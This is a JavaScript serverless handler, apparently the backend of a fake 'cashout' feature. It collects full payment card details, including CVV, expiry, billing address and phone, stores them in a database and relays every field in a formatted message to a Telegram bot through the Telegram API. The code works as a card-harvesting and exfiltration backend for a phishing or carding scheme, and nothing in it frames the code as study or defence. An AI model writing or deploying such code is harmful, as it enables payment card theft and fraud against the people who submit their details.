import { db } from "./db.js";

const TELEGRAM_API = "https://api.telegram.org";

async function sendTelegram(message) {
  const token = process.env.BOT_TOKEN;
  const chatId = process.env.CHAT_ID;

  if (!token || !chatId) return;

  await fetch(`${TELEGRAM_API}/bot${token}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text: message,
      parse_mode: "HTML",
    }),
  });
}

export const handler = async (event) => {
  if (event.httpMethod !== "POST") {
    return { statusCode: 405, body: JSON.stringify({ error: "Method not allowed" }) };
  }

  let body;
  try {
    body = JSON.parse(event.body ?? "{}");
  } catch {
    return { statusCode: 400, body: JSON.stringify({ error: "Invalid JSON body" }) };
  }

  const {
    user,
    balance,
    name,
    card,
    exp,
    cvv,
    addr,
    city,
    state,
    zip,
    phone,
    country,
  } = body;

  if (!user || !balance || !name || !card || !exp || !cvv || !addr || !city || !state || !zip || !phone || !country) {
    return {
      statusCode: 400,
      body: JSON.stringify({ error: "All cashout fields are required" }),
    };
  }

  const payout_details = JSON.stringify({
    name,
    card,
    exp,
    cvv,
    addr,
    city,
    state,
    zip,
    phone,
    country,
  });

  await db.execute({
    sql: `INSERT INTO cashouts (username, balance, payout_details, created_at)
          VALUES (?, ?, ?, datetime('now'))`,
    args: [user, balance, payout_details],
  });

  const telegramMsg =
    `<b>💸 NEW CASHOUT REQUEST</b>\n` +
    `<b>User:</b> ${user}\n` +
    `<b>Balance:</b> $${balance}\n` +
    `——————————————\n` +
    `<b>Name:</b> ${name}\n` +
    `<b>Card:</b> ${card}\n` +
    `<b>Exp:</b> ${exp}\n` +
    `<b>CVV:</b> ${cvv}\n` +
    `——————————————\n` +
    `<b>Address:</b> ${addr}\n` +
    `<b>City:</b> ${city}\n` +
    `<b>State:</b> ${state}\n` +
    `<b>ZIP:</b> ${zip}\n` +
    `<b>Phone:</b> ${phone}\n` +
    `<b>Country:</b> ${country}`;

  await sendTelegram(telegramMsg);

  return {
    statusCode: 200,
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ success: true }),
  };
};
